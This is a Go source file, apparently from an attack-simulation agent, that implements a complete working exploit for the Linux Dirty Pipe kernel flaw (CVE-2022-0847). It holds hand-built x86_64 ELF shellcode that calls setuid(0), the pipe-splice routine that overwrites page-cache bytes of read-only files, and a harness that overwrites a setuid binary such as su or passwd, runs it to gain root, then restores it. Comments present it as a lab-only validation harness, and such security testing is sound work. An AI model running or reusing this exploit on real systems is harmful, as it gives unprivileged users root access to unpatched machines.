//go:build linux && amd64

package agent

import (
	"context"
	"encoding/binary"
	"encoding/json"
	"errors"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"syscall"
	"time"

	"golang.org/x/sys/unix"
)

// runDirtyPipeBuiltin runs the built-in CVE-2022-0847 Dirty Pipe SUID-overwrite
// harness. It is compiled into the default linux/amd64 agent (no experimental
// build tag) and still requires the explicit EnablePrivescRun switch.
func runDirtyPipeBuiltin(ctx context.Context) (string, string, json.RawMessage, bool) {
	status, code, out := runDirtyPipeLabHarness(ctx)
	return status, code, out, true
}

func dirtyPipeError(code, msg string) (string, string, json.RawMessage) {
	out, _ := json.Marshal(map[string]any{"cve": "CVE-2022-0847", "error": msg, "code": code})
	return "error", code, out
}

// buildDirtyPipeELF builds a tiny x86_64 ET_EXEC ELF that calls setuid(0),
// setgid(0), opens outputPath with O_CREAT|O_EXCL|O_NOFOLLOW and writes
// "ROOT\n" (as euid 0), then exits. It is the payload classic Dirty Pipe
// overwrites a setuid binary with; only x86_64 Linux is supported.
func buildDirtyPipeELF(outputPath string) []byte {
	// Machine code:
	// xor edi,edi; mov eax,105; syscall; xor edi,edi; mov eax,106; syscall;
	// lea rdi,[rip+path]; mov esi,0x202c1; mov edx,0644; mov eax,2; syscall;
	// mov edi,eax; lea rsi,[rip+msg]; mov edx,5; mov eax,1; syscall;
	// mov eax,3; syscall; mov eax,60; xor edi,edi; syscall;
	code := []byte{
		0x31, 0xff, 0xb8, 0x69, 0x00, 0x00, 0x00, 0x0f, 0x05,
		0x31, 0xff, 0xb8, 0x6a, 0x00, 0x00, 0x00, 0x0f, 0x05,
		0x48, 0x8d, 0x3d, 0x00, 0x00, 0x00, 0x00, // lea rdi,[rip+disp] at 18, next 25
		0xbe, 0xc1, 0x02, 0x02, 0x00, // esi = O_WRONLY|O_CREAT|O_EXCL|O_TRUNC|O_NOFOLLOW
		0xba, 0xa4, 0x01, 0x00, 0x00, // edx = 0644
		0xb8, 0x02, 0x00, 0x00, 0x00, 0x0f, 0x05,
		0x89, 0xc7, // mov edi,eax
		0x48, 0x8d, 0x35, 0x00, 0x00, 0x00, 0x00, // lea rsi,[rip+disp] at 44, next 51
		0xba, 0x05, 0x00, 0x00, 0x00,
		0xb8, 0x01, 0x00, 0x00, 0x00, 0x0f, 0x05,
		0xb8, 0x03, 0x00, 0x00, 0x00, 0x0f, 0x05,
		0xb8, 0x3c, 0x00, 0x00, 0x00, 0x31, 0xff, 0x0f, 0x05,
	}
	pathOff := len(code)
	code = append(code, []byte(outputPath)...)
	code = append(code, 0)
	msgOff := len(code)
	code = append(code, []byte("ROOT\n")...)
	binary.LittleEndian.PutUint32(code[21:25], uint32(int32(pathOff-25)))
	binary.LittleEndian.PutUint32(code[47:51], uint32(int32(msgOff-51)))
	payload := make([]byte, 64+56+len(code))
	copy(payload, []byte{0x7f, 'E', 'L', 'F', 2, 1, 1, 0})
	le := binary.LittleEndian
	le.PutUint16(payload[16:], 2)                     // ET_EXEC
	le.PutUint16(payload[18:], 0x3e)                  // EM_X86_64
	le.PutUint32(payload[20:], 1)                     // version
	le.PutUint64(payload[24:], 0x400000+0x78)         // entry = vaddr + 120
	le.PutUint64(payload[32:], 64)                    // e_phoff
	le.PutUint16(payload[52:], 64)                    // e_ehsize
	le.PutUint16(payload[54:], 56)                    // e_phentsize
	le.PutUint16(payload[56:], 1)                     // e_phnum
	le.PutUint32(payload[64:], 1)                     // PT_LOAD
	le.PutUint32(payload[68:], 5)                     // PF_R | PF_X
	le.PutUint64(payload[72:], 0)                     // p_offset
	le.PutUint64(payload[80:], 0x400000)              // p_vaddr
	le.PutUint64(payload[88:], 0x400000)              // p_paddr
	le.PutUint64(payload[96:], uint64(len(payload)))  // p_filesz
	le.PutUint64(payload[104:], uint64(len(payload))) // p_memsz
	le.PutUint64(payload[112:], 0x1000)               // p_align
	copy(payload[120:], code)
	return payload
}

// dirtyPipeOverwrite uses CVE-2022-0847 to overwrite page-cache bytes at
// offset in a read-only-open file. It enforces Dirty Pipe's page-boundary and
// EOF limits.
func dirtyPipeOverwrite(path string, offset int64, data []byte) error {
	if offset <= 0 || len(data) == 0 {
		return errors.New("dirtypipe: offset and data required")
	}
	const page = int64(4096)
	if offset%page == 0 {
		return errors.New("dirtypipe: offset must not start at page boundary")
	}
	if offset+int64(len(data)) > (offset/page+1)*page {
		return errors.New("dirtypipe: write cannot cross page boundary")
	}
	fd, err := unix.Open(path, unix.O_RDONLY|unix.O_CLOEXEC, 0)
	if err != nil {
		return fmt.Errorf("dirtypipe: open %s: %w", path, err)
	}
	defer unix.Close(fd)
	var st unix.Stat_t
	if err := unix.Fstat(fd, &st); err != nil {
		return fmt.Errorf("dirtypipe: fstat: %w", err)
	}
	if offset+int64(len(data)) > st.Size {
		return fmt.Errorf("dirtypipe: write past EOF (%d > %d)", offset+int64(len(data)), st.Size)
	}
	var p [2]int
	if err := unix.Pipe2(p[:], unix.O_CLOEXEC); err != nil {
		return fmt.Errorf("dirtypipe: pipe2: %w", err)
	}
	defer unix.Close(p[0])
	defer unix.Close(p[1])
	size := 65536
	if sz, err := unix.FcntlInt(uintptr(p[1]), unix.F_GETPIPE_SZ, 0); err == nil && sz > 0 {
		size = sz
	}
	if size > 2<<20 {
		return fmt.Errorf("dirtypipe: unsupported pipe capacity %d", size)
	}
	fill := make([]byte, size)
	for written := 0; written < size; {
		n, err := unix.Write(p[1], fill[written:])
		if err != nil {
			if errors.Is(err, unix.EINTR) {
				continue
			}
			return fmt.Errorf("dirtypipe: fill pipe: %w", err)
		}
		if n <= 0 {
			return errors.New("dirtypipe: short pipe fill")
		}
		written += n
	}
	drain := make([]byte, size)
	for read := 0; read < size; {
		n, err := unix.Read(p[0], drain[read:])
		if err != nil {
			if errors.Is(err, unix.EINTR) {
				continue
			}
			return fmt.Errorf("dirtypipe: drain pipe: %w", err)
		}
		if n <= 0 {
			return errors.New("dirtypipe: short pipe drain")
		}
		read += n
	}
	spliceOff := offset - 1
	n, err := unix.Splice(fd, &spliceOff, p[1], nil, 1, 0)
	if err != nil {
		return fmt.Errorf("dirtypipe: splice: %w", err)
	}
	if n != 1 {
		return fmt.Errorf("dirtypipe: splice returned %d", n)
	}
	for written := 0; written < len(data); {
		n, err := unix.Write(p[1], data[written:])
		if err != nil {
			if errors.Is(err, unix.EINTR) {
				continue
			}
			return fmt.Errorf("dirtypipe: overwrite write after %d/%d bytes: %w", written, len(data), err)
		}
		if n <= 0 {
			return fmt.Errorf("dirtypipe: short overwrite %d/%d", written, len(data))
		}
		written += n
	}
	return nil
}

// runDirtyPipeLabHarness is a built-in lab-only CVE-2022-0847 harness. It
// overwrites a root-owned setuid ELF binary with a tiny ET_EXEC payload that
// runs with euid 0, creates a marker file owned by UID 0, then restores the
// original first page and removes the marker directory. Only x86_64 Linux is
// supported. This must only be run against a disposable lab VM snapshot.
func runDirtyPipeLabHarness(ctx context.Context) (string, string, json.RawMessage) {
	if runtime.GOARCH != "amd64" {
		return dirtyPipeError("ERR_LAB_HARNESS_REQUIRED", "built-in Dirty Pipe harness only supports linux/amd64")
	}
	if os.Geteuid() == 0 {
		return dirtyPipeError("ERR_HARNESS_FAILED", "agent is already root; refusing to claim Dirty Pipe privilege escalation")
	}
	var target string
	for _, p := range []string{"/usr/bin/su", "/bin/su", "/usr/bin/passwd", "/bin/passwd", "/usr/bin/chsh", "/usr/bin/chfn"} {
		info, err := os.Stat(p)
		if err == nil && info.Mode().IsRegular() && info.Mode()&os.ModeSetuid != 0 {
			target = p
			break
		}
	}
	if target == "" {
		return dirtyPipeError("ERR_LAB_HARNESS_REQUIRED", "no root-owned setuid ELF binary found for Dirty Pipe SUID overwrite")
	}
	orig, err := os.ReadFile(target)
	if err != nil {
		return dirtyPipeError("ERR_LAB_HARNESS_REQUIRED", "cannot read setuid target: "+err.Error())
	}
	if len(orig) < 256 || orig[0] != 0x7f {
		return dirtyPipeError("ERR_LAB_HARNESS_REQUIRED", "setuid target is not a sufficiently large ELF binary")
	}
	dir, err := os.MkdirTemp("/tmp", "atomic-lab-dp-")
	if err != nil {
		return dirtyPipeError("ERR_LAB_HARNESS_REQUIRED", "cannot create lab directory: "+err.Error())
	}
	_ = os.Chmod(dir, 0o700)
	rootFile := filepath.Join(dir, "rooted")
	payload := buildDirtyPipeELF(rootFile)
	if len(payload) >= len(orig) || len(payload) > 4096 {
		_ = os.RemoveAll(dir)
		return dirtyPipeError("ERR_LAB_HARNESS_REQUIRED", "setuid target is too small for the ELF payload")
	}
	_ = os.Remove(rootFile)
	overwritten := false
	restore := func() error {
		if !overwritten {
			return nil
		}
		end := len(orig)
		if end > 4096 {
			end = 4096
		}
		if err := dirtyPipeOverwrite(target, 1, orig[1:end]); err != nil {
			return err
		}
		overwritten = false
		return nil
	}
	defer func() {
		if overwritten {
			_ = restore()
		}
		_ = os.Remove(rootFile)
		_ = os.RemoveAll(dir)
	}()
	if err := dirtyPipeOverwrite(target, 1, payload[1:]); err != nil {
		return dirtyPipeError("ERR_HARNESS_FAILED", "dirtypipe overwrite failed: "+err.Error())
	}
	overwritten = true
	runCtx, cancel := context.WithTimeout(ctx, 10*time.Second)
	defer cancel()
	runErr := exec.CommandContext(runCtx, target).Run()
	if runCtx.Err() != nil {
		code := "ERR_HARNESS_FAILED"
		if errors.Is(runCtx.Err(), context.DeadlineExceeded) {
			code = "ERR_TIMEOUT"
		}
		return dirtyPipeError(code, "executing overwritten setuid target failed: "+runCtx.Err().Error())
	}
	info, statErr := os.Stat(rootFile)
	if statErr != nil {
		return dirtyPipeError("ERR_HARNESS_FAILED", "setuid payload did not create marker (exec err="+fmt.Sprint(runErr)+"): "+statErr.Error())
	}
	st, ok := info.Sys().(*syscall.Stat_t)
	if !ok || st.Uid != 0 {
		return dirtyPipeError("ERR_HARNESS_FAILED", "marker file was not created with UID 0")
	}
	data, _ := os.ReadFile(rootFile)
	if strings.TrimSpace(string(data)) != "ROOT" {
		return dirtyPipeError("ERR_HARNESS_FAILED", "marker file content unexpected")
	}
	if err := restore(); err != nil {
		return dirtyPipeError("ERR_HARNESS_RESTORE_FAILED", "setuid target restore failed: "+err.Error())
	}
	out, _ := json.Marshal(map[string]any{
		"cve": "CVE-2022-0847", "harness": "builtin-dirtypipe-suid-elf", "exit_code": 0,
		"target": target, "marker_uid": 0, "output": "ROOT\n",
		"note": "built-in lab Dirty Pipe harness executed setuid payload, verified UID 0 marker, restored target first page",
	})
	return "ok", "", out
}
